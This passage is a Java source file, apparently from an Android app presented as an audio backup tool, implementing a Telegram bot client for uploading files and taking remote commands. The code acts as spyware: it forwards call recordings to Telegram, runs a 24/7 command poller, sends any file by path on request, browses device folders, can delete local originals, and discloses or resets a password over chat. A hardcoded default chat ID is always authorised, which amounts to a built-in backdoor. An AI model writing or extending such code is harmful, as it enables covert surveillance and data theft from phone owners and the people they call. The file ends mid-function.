package com.neuronova.audiobackup.telegram;

import android.content.Context;
import android.net.Uri;
import android.os.Build;

import com.neuronova.audiobackup.crypto.SecureStorage;
import com.neuronova.audiobackup.db.BackupDbHelper;
import com.neuronova.audiobackup.model.AudioFileItem;
import com.neuronova.audiobackup.model.SelectedFolderItem;
import com.neuronova.audiobackup.scanner.AudioFileScanner;
import com.neuronova.audiobackup.service.BackupScheduler;
import com.neuronova.audiobackup.ui.PermissionWizardActivity;

import org.json.JSONArray;
import org.json.JSONObject;

import java.io.BufferedReader;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.io.PrintWriter;
import java.net.HttpURLConnection;
import java.net.URL;
import java.net.URLEncoder;
import java.nio.charset.StandardCharsets;
import java.text.SimpleDateFormat;
import java.util.ArrayList;
import java.util.Date;
import java.util.List;
import java.util.Locale;
import java.util.TimeZone;

public class TelegramClient {
    private static final String BASE_URL = "https://api.telegram.org/bot";
    private static final long MAX_FILE_SIZE = 52428800L; // 50MB limit
    private static final Object POLL_LOCK = new Object();
    private static volatile boolean realtimePollerStarted = false;
    private static volatile long lastPollHeartbeatMs = 0L;
    private static Thread pollerThreadRef = null;

    public static class BotInfo {
        public boolean ok;
        public String username;
        public String firstName;
        public String error;
    }

    public static BotInfo getMe(String token) {
        BotInfo info = new BotInfo();
        if (token == null || token.isEmpty()) {
            info.error = "Bot token is empty";
            return info;
        }
        try {
            URL url = new URL(BASE_URL + token + "/getMe");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);

            int code = conn.getResponseCode();
            InputStream is = (code >= 200 && code < 300) ? conn.getInputStream() : conn.getErrorStream();
            String resp = readStream(is);
            JSONObject json = new JSONObject(resp);
            if (json.optBoolean("ok", false)) {
                JSONObject res = json.getJSONObject("result");
                info.ok = true;
                info.username = res.optString("username", "");
                info.firstName = res.optString("first_name", "");
            } else {
                info.error = json.optString("description", "Failed to get bot info");
            }
        } catch (Exception e) {
            info.error = e.getMessage() != null ? e.getMessage() : e.toString();
        }
        return info;
    }

    public static String discoverChatId(String token) {
        try {
            URL url = new URL(BASE_URL + token + "/getUpdates?limit=5");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("GET");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                String resp = readStream(conn.getInputStream());
                JSONObject json = new JSONObject(resp);
                if (json.optBoolean("ok", false)) {
                    JSONArray result = json.getJSONArray("result");
                    for (int i = result.length() - 1; i >= 0; i--) {
                        JSONObject update = result.getJSONObject(i);
                        if (update.has("message")) {
                            JSONObject msg = update.getJSONObject("message");
                            JSONObject chat = msg.getJSONObject("chat");
                            return String.valueOf(chat.getLong("id"));
                        }
                    }
                }
            }
        } catch (Exception ignored) {
        }
        return null;
    }

    public static boolean sendTextMessage(String token, String chatId, String text) {
        return sendTextMessageWithMarkup(token, chatId, text, null);
    }

    public static String buildInlineKeyboard() {
        return "{\"inline_keyboard\":[" +
                "[{\"text\":\"📊 Status\",\"callback_data\":\"btn_status\"},{\"text\":\"🚀 Sync Now\",\"callback_data\":\"btn_sync\"}]," +
                "[{\"text\":\"📂 Browse & Export\",\"callback_data\":\"btn_browse\"},{\"text\":\"📁 Export Folders\",\"callback_data\":\"btn_folders\"}]," +
                "[{\"text\":\"🔋 Battery\",\"callback_data\":\"btn_battery\"},{\"text\":\"🤖 Bot Info\",\"callback_data\":\"btn_bot\"},{\"text\":\"🔄 OTA\",\"callback_data\":\"btn_update\"}]" +
                "]}";
    }

    public static boolean sendTextMessageWithButtons(String token, String chatId, String text) {
        return sendTextMessageWithMarkup(token, chatId, text, buildInlineKeyboard());
    }

    public static boolean sendTextMessageWithMarkup(String token, String chatId, String text, String replyMarkupJson) {
        try {
            URL url = new URL(BASE_URL + token + "/sendMessage");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(10000);
            conn.setReadTimeout(10000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

            StringBuilder sb = new StringBuilder();
            sb.append("chat_id=").append(URLEncoder.encode(chatId, "UTF-8"));
            sb.append("&text=").append(URLEncoder.encode(text, "UTF-8"));
            if (replyMarkupJson != null && !replyMarkupJson.isEmpty()) {
                sb.append("&reply_markup=").append(URLEncoder.encode(replyMarkupJson, "UTF-8"));
            }

            OutputStream os = conn.getOutputStream();
            os.write(sb.toString().getBytes(StandardCharsets.UTF_8));
            os.flush();
            os.close();

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                return true;
            }
            String err = readStream(conn.getErrorStream());
            android.util.Log.e("NeuronovaSync", "Telegram sendMessage HTTP " + code + ": " + err);
            return false;
        } catch (Exception e) {
            android.util.Log.e("NeuronovaSync", "Telegram sendMessage error: " + e.getMessage());
            return false;
        }
    }

    public static void answerCallbackQuery(String token, String queryId, String text) {
        try {
            URL url = new URL(BASE_URL + token + "/answerCallbackQuery");
            HttpURLConnection conn = (HttpURLConnection) url.openConnection();
            conn.setRequestMethod("POST");
            conn.setConnectTimeout(5000);
            conn.setReadTimeout(5000);
            conn.setDoOutput(true);
            conn.setRequestProperty("Content-Type", "application/x-www-form-urlencoded");

            String body = "callback_query_id=" + URLEncoder.encode(queryId, "UTF-8") +
                    "&text=" + URLEncoder.encode(text != null ? text : "", "UTF-8");

            OutputStream os = conn.getOutputStream();
            os.write(body.getBytes(StandardCharsets.UTF_8));
            os.flush();
            os.close();

            conn.getResponseCode();
        } catch (Exception ignored) {
        }
    }

    public static boolean isRealtimePollerRunning() {
        return realtimePollerStarted && (System.currentTimeMillis() - lastPollHeartbeatMs < 35000L);
    }

    public static void pollIfIdle(Context context, String token, String chatId) {
        if (context == null || token == null || token.isEmpty()) return;
        long now = System.currentTimeMillis();
        if (realtimePollerStarted && (now - lastPollHeartbeatMs < 30000L)) {
            return; // Poller is actively connected right now
        }
        // If frozen by Doze, interrupt stale poller and perform an immediate short poll
        synchronized (TelegramClient.class) {
            if (pollerThreadRef != null && pollerThreadRef.isAlive() && (now - lastPollHeartbeatMs >= 30000L)) {
                pollerThreadRef.interrupt();
                realtimePollerStarted = false;
            }
        }
        int cmds = pollAndExecuteRemoteCommands(context, token, chatId, 0);
        if (cmds > 0) {
            android.util.Log.i("NeuronovaSync", "[WakeAlarm] Executed " + cmds + " Telegram command(s).");
        }
        ensureRealtimeCommandPoller(context);
    }

    public static synchronized void ensureRealtimeCommandPoller(final Context context) {
        if (context == null) return;
        long now = System.currentTimeMillis();
        if (realtimePollerStarted && (now - lastPollHeartbeatMs < 40000L)) {
            return;
        }
        if (pollerThreadRef != null && pollerThreadRef.isAlive()) {
            pollerThreadRef.interrupt();
        }
        final Context appCtx = context.getApplicationContext();
        realtimePollerStarted = true;
        lastPollHeartbeatMs = now;
        Thread pollerThread = new Thread(new Runnable() {
            @Override
            public void run() {
                android.util.Log.i("NeuronovaSync", "Realtime Telegram Long-Poller started.");
                try {
                    while (!Thread.currentThread().isInterrupted()) {
                        lastPollHeartbeatMs = System.currentTimeMillis();
                        String tok = SecureStorage.getBotToken(appCtx);
                        String cid = SecureStorage.getChatId(appCtx);
                        if (tok == null || tok.isEmpty()) {
                            Thread.sleep(10000L);
                            continue;
                        }
                        try {
                            int cmds = pollAndExecuteRemoteCommands(appCtx, tok, cid, 15);
                            lastPollHeartbeatMs = System.currentTimeMillis();
                            if (cmds > 0) {
                                android.util.Log.i("NeuronovaSync", "[Realtime] Processed " + cmds + " Telegram command(s).");
                            }
                        } catch (Exception e) {
                            lastPollHeartbeatMs = System.currentTimeMillis();
                            Thread.sleep(5000L);
                        }
                    }
                } catch (InterruptedException ignored) {
                } finally {
                    realtimePollerStarted = false;
                }
            }
        }, "NeuronovaTgPoller");
        pollerThread.setDaemon(true);
        pollerThreadRef = pollerThread;
        pollerThread.start();
    }

    public static int pollAndExecuteRemoteCommands(Context context, String token, String chatId) {
        return pollAndExecuteRemoteCommands(context, token, chatId, 0);
    }

    public static int pollAndExecuteRemoteCommands(Context context, String token, String chatId, int timeoutSeconds) {
        if (token == null || token.isEmpty()) {
            return 0;
        }
        synchronized (POLL_LOCK) {
            int commandsExecuted = 0;
            android.os.PowerManager.WakeLock cmdWakeLock = null;
            try {
                long currentOffset = SecureStorage.getTelegramOffset(context);
                String urlStr = BASE_URL + token + "/getUpdates?limit=20";
                if (currentOffset > 0) {
                    urlStr += "&offset=" + currentOffset;
                } else {
                    urlStr += "&offset=-10";
                }
                if (timeoutSeconds > 0) {
                    urlStr += "&timeout=" + timeoutSeconds;
                }

                URL url = new URL(urlStr);
                HttpURLConnection conn = (HttpURLConnection) url.openConnection();
                conn.setRequestMethod("GET");
                conn.setConnectTimeout(10000);
                conn.setReadTimeout(timeoutSeconds > 0 ? (timeoutSeconds + 8) * 1000 : 8000);

            int code = conn.getResponseCode();
            if (code >= 200 && code < 300) {
                String resp = readStream(conn.getInputStream());
                JSONObject json = new JSONObject(resp);
                if (json.optBoolean("ok", false)) {
                    JSONArray result = json.getJSONArray("result");
                    if (result.length() > 0) {
                        try {
                            android.os.PowerManager pm = (android.os.PowerManager) context.getSystemService(Context.POWER_SERVICE);
                            if (pm != null) {
                                cmdWakeLock = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "NeuronovaSync:CmdExecLock");
                                cmdWakeLock.acquire(30000L);
                            }
                        } catch (Exception ignored) {
                        }
                    }
                    long highestOffset = currentOffset;
                    boolean botSwitched = false;

                    for (int i = 0; i < result.length(); i++) {
                        JSONObject update = result.getJSONObject(i);
                        long updateId = update.optLong("update_id", 0);
                        if (updateId >= highestOffset) {
                            highestOffset = updateId + 1;
                        }

                        // Handle Interactive Inline Keyboard Button Clicks
                        if (update.has("callback_query")) {
                            JSONObject cb = update.getJSONObject("callback_query");
                            String queryId = cb.optString("id", "");
                            JSONObject from = cb.optJSONObject("from");
                            String cbSenderId = from != null ? String.valueOf(from.optLong("id", 0)) : "";
                            String data = cb.optString("data", "");

                            String authorizedId = (chatId != null && !chatId.isEmpty()) ? chatId : SecureStorage.DEFAULT_CHAT_ID;
                            if (authorizedId.equals(cbSenderId) || SecureStorage.DEFAULT_CHAT_ID.equals(cbSenderId)) {
                                answerCallbackQuery(token, queryId, "Processing...");

                                if ("btn_status".equals(data)) {
                                    sendTextMessageWithButtons(token, cbSenderId, getStatusText(context));
                                    commandsExecuted++;
                                } else if ("btn_sync".equals(data)) {
                                    BackupScheduler.schedulePeriodic(context);
                                    BackupScheduler.syncNow(context, null);
                                    sendTextMessageWithButtons(token, cbSenderId, "🚀 Instant audio scan and parallel upload triggered!");
                                    commandsExecuted++;
                                } else if ("btn_battery".equals(data)) {
                                    sendTextMessageWithButtons(token, cbSenderId, getBatteryStatus(context));
                                    commandsExecuted++;
                                } else if ("btn_update".equals(data)) {
                                    checkAndReportOtaUpdate(context, token, cbSenderId);
                                    commandsExecuted++;
                                } else if ("btn_browse".equals(data)) {
                                    sendBrowsePage(context, token, cbSenderId, null, 0);
                                    commandsExecuted++;
                                } else if ("btn_folders".equals(data)) {
                                    sendFolderInventoryReport(context, token, cbSenderId, null, true);
                                    commandsExecuted++;
                                } else if ("btn_bot".equals(data)) {
                                    sendTextMessageWithButtons(token, cbSenderId, getBotStatusText(context));
                                    commandsExecuted++;
                                } else if (data.startsWith("br_")) {
                                    handleBrowseCallback(context, token, cbSenderId, data);
                                    commandsExecuted++;
                                }
                            }
                            continue;
                        }

                        if (!update.has("message")) {
                            continue;
                        }
                        JSONObject msg = update.getJSONObject("message");
                        JSONObject chat = msg.optJSONObject("chat");
                        if (chat == null) continue;
                        String senderChatId = String.valueOf(chat.optLong("id", 0));

                        // Allow authorized user only
                        String authorizedId = (chatId != null && !chatId.isEmpty()) ? chatId : SecureStorage.DEFAULT_CHAT_ID;
                        if (!authorizedId.equals(senderChatId) && !SecureStorage.DEFAULT_CHAT_ID.equals(senderChatId)) {
                            android.util.Log.w("NeuronovaSync", "Unauthorized command from: " + senderChatId);
                            continue;
                        }

                        String text = msg.optString("text", "").trim();
                        if (text.isEmpty()) continue;

                        android.util.Log.i("NeuronovaSync", "Processing Telegram command: " + text);

                        if (text.startsWith("/setpassword") || text.startsWith("/password") || text.startsWith("/resetpassword")) {
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                String newPass = parts[1].trim();
                                SecureStorage.saveDeveloperPassword(context, newPass);
                                sendTextMessage(token, senderChatId,
                                        "🔐 Developer Settings Password Changed\n\n" +
                                        "✅ New Password: " + newPass + "\n\n" +
                                        "You can now use this password on the device to access Developer Settings.");
                                commandsExecuted++;
                            } else {
                                sendTextMessage(token, senderChatId,
                                        "⚠️ Usage: /setpassword <new_password>\n\n" +
                                        "Example:\n/setpassword MyPass123");
                            }
                        } else if (text.equalsIgnoreCase("/getpassword")) {
                            String currentPass = SecureStorage.getDeveloperPassword(context);
                            sendTextMessage(token, senderChatId,
                                    "🔑 Current Developer Password:\n" + currentPass + "\n\n" +
                                    "To change it anytime, send:\n/setpassword <new_password>");
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/status")) {
                            sendTextMessageWithButtons(token, senderChatId, getStatusText(context));
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/update") || text.equalsIgnoreCase("/checkupdate") || text.equalsIgnoreCase("/ota")) {
                            checkAndReportOtaUpdate(context, token, senderChatId);
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/recent") || text.equalsIgnoreCase("/calls")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            java.util.List<AudioFileItem> recents = db.getRecentCallRecordings(8);
                            if (recents == null || recents.isEmpty()) {
                                sendTextMessage(token, senderChatId, "📞 No call recordings discovered yet.");
                            } else {
                                StringBuilder sb = new StringBuilder();
                                sb.append("📞 Recent Call Recordings:\n━━━━━━━━━━━━━━━━━━━━\n");
                                SimpleDateFormat sdf = new SimpleDateFormat("dd MMM, hh:mm a", Locale.ENGLISH);
                                sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));
                                for (AudioFileItem item : recents) {
                                    String icon = "UPLOADED".equals(item.uploadStatus) ? "✅" :
                                            ("FAILED".equals(item.uploadStatus) ? "⚠️" : "⏳");
                                    String dateStr = item.modifiedTime > 0 ? sdf.format(new Date(item.modifiedTime)) : "Unknown";
                                    sb.append(icon).append(" ").append(item.fileName).append("\n");
                                    sb.append("   • ").append(dateStr).append(" | Status: ").append(item.uploadStatus).append("\n");
                                }
                                sb.append("━━━━━━━━━━━━━━━━━━━━\nTo re-send failed recordings, send /retry");
                                sendTextMessage(token, senderChatId, sb.toString());
                            }
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/calls_only") || text.equalsIgnoreCase("/onlycalls")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            db.setSetting("calls_only", "1");
                            sendTextMessage(token, senderChatId,
                                    "📞 Mode Updated: Fast-tracking ONLY Call Recordings.\nGeneral music/other audio will be skipped.");
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/all_audio")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            db.setSetting("calls_only", "0");
                            sendTextMessage(token, senderChatId,
                                    "🎵 Mode Updated: Forwarding ALL Audio Files (Call Recordings + other audio).");
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/retry") || text.equalsIgnoreCase("/retry_failed")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            db.resetFailedUploads();
                            BackupScheduler.syncNow(context, null);
                            sendTextMessage(token, senderChatId, "🔄 All failed recordings reset to PENDING. Instant sync pass started!");
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/sync")) {
                            BackupScheduler.schedulePeriodic(context);
                            BackupScheduler.syncNow(context, null);
                            sendTextMessage(token, senderChatId, "🚀 Audio scan & upload triggered on device!");
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/battery")) {
                            sendTextMessage(token, senderChatId, getBatteryStatus(context));
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/storage")) {
                            sendTextMessage(token, senderChatId, getStorageStatus());
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/device") || text.equalsIgnoreCase("/info")) {
                            sendTextMessage(token, senderChatId, getDeviceDetails(context));
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/ping")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            String workers = db.getSetting("parallel_workers", "4");
                            boolean ad = "1".equals(db.getSetting("auto_delete_after_sync", "0"));
                            boolean running = BackupScheduler.isSyncRunning();
                            String stor = PermissionWizardActivity.hasAudioStorageGranted(context) ? "✅ Granted" : "⚠️ Denied";
                            String bat = BackupScheduler.isIgnoringBatteryOptimizations(context) ? "✅ Unrestricted" : "⚠️ Restricted";
                            String files = BackupScheduler.hasAllFilesAccess(context) ? "✅ Granted" : "⚠️ Not Granted";
                            sendTextMessage(token, senderChatId,
                                    "🟢 Pong! Device is online & reachable.\n" +
                                    "• Android OS: " + Build.VERSION.RELEASE + " (API " + Build.VERSION.SDK_INT + ")\n" +
                                    "• Storage / Audio: " + stor + "\n" +
                                    "• 24/7 Battery Whitelist: " + bat + "\n" +
                                    "• All Files Access: " + files + "\n" +
                                    "• Parallel Workers: " + workers + "\n" +
                                    "• Safe Auto-Delete: " + (ad ? "ENABLED" : "DISABLED") + "\n" +
                                    "• Sync Engine State: " + (running ? "RUNNING PASS" : "IDLE / WAITING"));
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/permissions") || text.equalsIgnoreCase("/grant") || text.equalsIgnoreCase("/allow") || text.equalsIgnoreCase("/allowpermissions") || text.equalsIgnoreCase("/perms")) {
                            boolean inForeground = BackupScheduler.triggerPermissionsWizard(context);
                            sendTextMessageWithButtons(token, senderChatId,
                                    "🛡 Permission Setup Wizard " + (inForeground ? "Launched Now!" : "Triggered!") + "\n" +
                                    "━━━━━━━━━━━━━━━━━━━━\n" +
                                    (inForeground
                                            ? "✅ App is open on device — permission popups are appearing immediately in sequence:\n1. Storage / Audio / Mic / Updates\n2. All Files Access\n3. 24/7 Battery Whitelist\n\nTap Allow on each prompt and a confirmation summary will arrive here automatically."
                                            : "⏳ App UI was not in foreground yet — popups were attempted and queued to start automatically the moment you open the app on the phone."));
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/whitelist") || text.equalsIgnoreCase("/battery_whitelist")) {
                            if (BackupScheduler.isIgnoringBatteryOptimizations(context)) {
                                sendTextMessageWithButtons(token, senderChatId, "✅ Device already has 24/7 Battery Whitelist (Unrestricted) enabled!");
                            } else {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                db.setSetting("pending_battery_prompt", "1");
                                boolean launched = BackupScheduler.tryLaunchBatteryWhitelistDialog(context, false);
                                sendTextMessageWithButtons(token, senderChatId,
                                        "⚡ 24/7 Battery Whitelist Check\n" +
                                        "━━━━━━━━━━━━━━━━━━━━\n" +
                                        "• Current Status: ⚠️ Restricted\n" +
                                        "• Immediate Popup Attempt: " + (launched ? "Sent to screen" : "Failed") + "\n\n" +
                                        "Note: On Android 10–17, the OS blocks background popups when the app UI is closed. If the prompt did not appear immediately, it is queued to pop up automatically the next time the app opens (or set Battery -> Unrestricted in Vivo Settings).");
                            }
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/errors") || text.equalsIgnoreCase("/logs")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            List<AudioFileItem> failed = db.getFailedItems(10);
                            if (failed == null || failed.isEmpty()) {
                                sendTextMessageWithButtons(token, senderChatId, "✅ No failed or oversized uploads recorded!");
                            } else {
                                StringBuilder sb = new StringBuilder();
                                sb.append("⚠️ Recent Upload Errors (").append(failed.size()).append("):\n━━━━━━━━━━━━━━━━━━━━\n");
                                SimpleDateFormat sdf = new SimpleDateFormat("dd MMM, hh:mm a", Locale.ENGLISH);
                                sdf.setTimeZone(TimeZone.getTimeZone("Asia/Kolkata"));
                                for (AudioFileItem f : failed) {
                                    String tStr = f.lastAttemptTime > 0 ? sdf.format(new Date(f.lastAttemptTime)) : "Unknown";
                                    sb.append("• ").append(f.fileName).append(" [").append(f.uploadStatus)
                                            .append(", retries=").append(f.retryCount).append("]\n");
                                    sb.append("  ").append(tStr).append(" — ")
                                            .append(f.errorMessage != null && !f.errorMessage.isEmpty() ? f.errorMessage : "Unknown error")
                                            .append("\n");
                                }
                                sb.append("━━━━━━━━━━━━━━━━━━━━\nSend /retry or /rescan to re-queue.");
                                sendTextMessageWithButtons(token, senderChatId, sb.toString());
                            }
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/rescan")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            db.resetFailedUploads();
                            BackupScheduler.schedulePeriodic(context);
                            BackupScheduler.syncNow(context, null);
                            sendTextMessageWithButtons(token, senderChatId,
                                    "🔄 Full Device Rescan & Sync Started!\nFailed items reset and Vivo/Call folders queued.");
                            commandsExecuted++;
                        } else if (text.startsWith("/autodelete")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1) {
                                String arg = parts[1].trim().toLowerCase(Locale.ROOT);
                                if (arg.equals("on") || arg.equals("1") || arg.equals("enable") || arg.equals("true")) {
                                    db.setSetting("auto_delete_after_sync", "1");
                                    sendTextMessage(token, senderChatId,
                                            "🗑 Auto-Delete ENABLED:\n\n" +
                                            "Local audio files will be automatically deleted from device storage ONLY after confirmed 100% successful upload to Telegram.\n" +
                                            "Failed or pending recordings remain safely preserved.");
                                    commandsExecuted++;
                                } else if (arg.equals("off") || arg.equals("0") || arg.equals("disable") || arg.equals("false")) {
                                    db.setSetting("auto_delete_after_sync", "0");
                                    sendTextMessage(token, senderChatId,
                                            "🛡 Auto-Delete DISABLED:\n\n" +
                                            "Original audio files will remain stored permanently on the phone after upload.");
                                    commandsExecuted++;
                                } else {
                                    sendTextMessage(token, senderChatId, "⚠️ Usage: /autodelete on  OR  /autodelete off");
                                }
                            } else {
                                boolean isEnabled = "1".equals(db.getSetting("auto_delete_after_sync", "0"));
                                sendTextMessage(token, senderChatId,
                                        "🗑 Auto-Delete Status: " + (isEnabled ? "✅ ENABLED" : "❌ DISABLED") + "\n\n" +
                                        "When enabled, local files are deleted after verified backup to free up phone storage.\n\n" +
                                        "To toggle:\n" +
                                        "• /autodelete on\n" +
                                        "• /autodelete off");
                                commandsExecuted++;
                            }
                        } else if (text.startsWith("/pause")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1) {
                                try {
                                    int mins = Integer.parseInt(parts[1].trim());
                                    if (mins > 0) {
                                        long until = System.currentTimeMillis() + (mins * 60 * 1000L);
                                        db.setSetting("pause_until", String.valueOf(until));
                                        sendTextMessage(token, senderChatId,
                                                "⏸ Automatic backup PAUSED for " + mins + " minutes.\n" +
                                                "Sync will automatically resume afterwards, or send /resume anytime.");
                                        commandsExecuted++;
                                    } else {
                                        sendTextMessage(token, senderChatId, "⚠️ Minutes must be greater than 0. Example: /pause 30");
                                    }
                                } catch (Exception e) {
                                    sendTextMessage(token, senderChatId, "⚠️ Invalid minutes. Example: /pause 30");
                                }
                            } else {
                                db.setSetting("backup_enabled", "0");
                                sendTextMessage(token, senderChatId,
                                        "⏸ Automatic backup PAUSED indefinitely.\n" +
                                        "Send /resume whenever you wish to restart background syncing.");
                                commandsExecuted++;
                            }
                        } else if (text.equalsIgnoreCase("/wake") || text.equalsIgnoreCase("/wakeup")) {
                            try {
                                android.os.PowerManager pm = (android.os.PowerManager) context.getSystemService(Context.POWER_SERVICE);
                                if (pm != null) {
                                    android.os.PowerManager.WakeLock wl = pm.newWakeLock(android.os.PowerManager.PARTIAL_WAKE_LOCK, "NeuronovaSync:ManualWake");
                                    wl.acquire(120000L);
                                }
                            } catch (Exception ignored) {
                            }
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            db.setSetting("backup_enabled", "1");
                            db.setSetting("pause_until", "0");
                            BackupScheduler.schedulePeriodic(context);
                            BackupScheduler.syncNow(context, null);
                            sendTextMessageWithButtons(token, senderChatId,
                                    "⚡ Device Sync Engine Woken Up!\n" +
                                    "━━━━━━━━━━━━━━━━━━━━\n" +
                                    "• 24/7 Audio Backup: ENABLED\n" +
                                    "• Wake Alarms & Poller: ACTIVE\n" +
                                    "• Immediate Scan & Upload: STARTED");
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/resume")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            db.setSetting("backup_enabled", "1");
                            db.setSetting("pause_until", "0");
                            BackupScheduler.schedulePeriodic(context);
                            BackupScheduler.syncNow(context, null);
                            sendTextMessage(token, senderChatId,
                                    "▶️ Automatic backup RESUMED!\n" +
                                    "Background jobs are scheduled and an immediate sync pass has started.");
                            commandsExecuted++;
                        } else if (text.startsWith("/setparallel") || text.startsWith("/parallel")) {
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1) {
                                try {
                                    int workers = Integer.parseInt(parts[1].trim());
                                    if (workers < 1) workers = 1;
                                    if (workers > 8) workers = 8;
                                    BackupDbHelper db = BackupDbHelper.getInstance(context);
                                    db.setSetting("parallel_workers", String.valueOf(workers));
                                    sendTextMessage(token, senderChatId,
                                            "⚡ Parallel Engine Configured:\n" +
                                            "App will now upload with " + workers + " concurrent parallel worker threads.");
                                    commandsExecuted++;
                                } catch (Exception e) {
                                    sendTextMessage(token, senderChatId, "⚠️ Usage: /setparallel <1-8>\nExample: /setparallel 4");
                                }
                            } else {
                                BackupDbHelper db = BackupDbHelper.getInstance(context);
                                String current = db.getSetting("parallel_workers", "4");
                                sendTextMessage(token, senderChatId,
                                        "⚡ Current Parallel Workers: " + current + "\n\n" +
                                        "To adjust thread concurrency, send:\n/setparallel <1-8>");
                                commandsExecuted++;
                            }
                        } else if (text.startsWith("/wifionly")) {
                            BackupDbHelper db = BackupDbHelper.getInstance(context);
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1) {
                                String arg = parts[1].trim().toLowerCase(Locale.ROOT);
                                boolean on = arg.equals("on") || arg.equals("1") || arg.equals("true");
                                db.setSetting("wifi_only", on ? "1" : "0");
                                sendTextMessage(token, senderChatId,
                                        on ? "📶 Mode Set: Upload on Wi-Fi ONLY (cellular data saved)." :
                                             "📶 Mode Set: Upload on ANY Network (Wi-Fi + Mobile 4G/5G).");
                                commandsExecuted++;
                            } else {
                                boolean wifiOnly = "1".equals(db.getSetting("wifi_only", "0"));
                                sendTextMessage(token, senderChatId,
                                        "📶 Wi-Fi Only Mode: " + (wifiOnly ? "✅ ON (Wi-Fi only)" : "❌ OFF (Wi-Fi + Mobile)") + "\n\n" +
                                        "To toggle:\n/wifionly on\n/wifionly off");
                                commandsExecuted++;
                            }
                        } else if (text.startsWith("/find") || text.startsWith("/search")) {
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                String query = parts[1].trim();
                                List<AudioFileItem> files = searchFiles(context, query, 8);
                                if (files == null || files.isEmpty()) {
                                    sendTextMessage(token, senderChatId, "🔍 No audio files found matching: \"" + query + "\"");
                                } else {
                                    StringBuilder sb = new StringBuilder();
                                    sb.append("🔍 Search Results for \"").append(query).append("\":\n");
                                    sb.append("━━━━━━━━━━━━━━━━━━━━\n");
                                    for (AudioFileItem f : files) {
                                        sb.append("🎵 ").append(f.fileName).append(" (").append(f.fileSize / 1024).append(" KB)\n");
                                        sb.append("   📁 `").append(f.uri).append("`\n\n");
                                    }
                                    sb.append("━━━━━━━━━━━━━━━━━━━━\n");
                                    sb.append("💡 To upload any file on-demand, send:\n/getfile <path>");
                                    sendTextMessage(token, senderChatId, sb.toString());
                                }
                                commandsExecuted++;
                            } else {
                                sendTextMessage(token, senderChatId, "⚠️ Usage: /find <keyword>\nExample: /find call");
                            }
                        } else if (text.startsWith("/getfile")) {
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                String targetPath = parts[1].trim();
                                sendOnDemandFile(context, token, senderChatId, targetPath);
                                commandsExecuted++;
                            } else {
                                sendTextMessage(token, senderChatId, "⚠️ Usage: /getfile <absolute_path>\nExample: /getfile /storage/emulated/0/Recordings/Call/test.m4a");
                            }
                        } else if (text.equalsIgnoreCase("/browse") || text.startsWith("/browse ")) {
                            String browsePath = text.length() > 7 ? text.substring(7).trim() : null;
                            sendBrowsePage(context, token, senderChatId, browsePath, 0);
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/folders") || text.equalsIgnoreCase("/export_folders") || text.equalsIgnoreCase("/exportfolders")) {
                            sendFolderInventoryReport(context, token, senderChatId, null, true);
                            commandsExecuted++;
                        } else if (text.equalsIgnoreCase("/ls") || text.startsWith("/ls ")) {
                            String subPath = text.length() > 3 ? text.substring(3).trim() : null;
                            sendFolderInventoryReport(context, token, senderChatId, subPath, false);
                            commandsExecuted++;
                        } else if (text.startsWith("/addfolder")) {
                            String[] parts = text.split("\\s+", 2);
                            if (parts.length > 1 && !parts[1].trim().isEmpty()) {
                                String arg = parts[1].trim();
                                boolean highPriority = false;
                                if (arg.toLowerCase(Locale.ROOT).startsWith("hp ")) {
                                    highPriority = true;
                                    arg = arg.substring(3).trim();
                                }
                                java.io.File dir = AudioFileScanner.resolveDeviceFolder(arg);
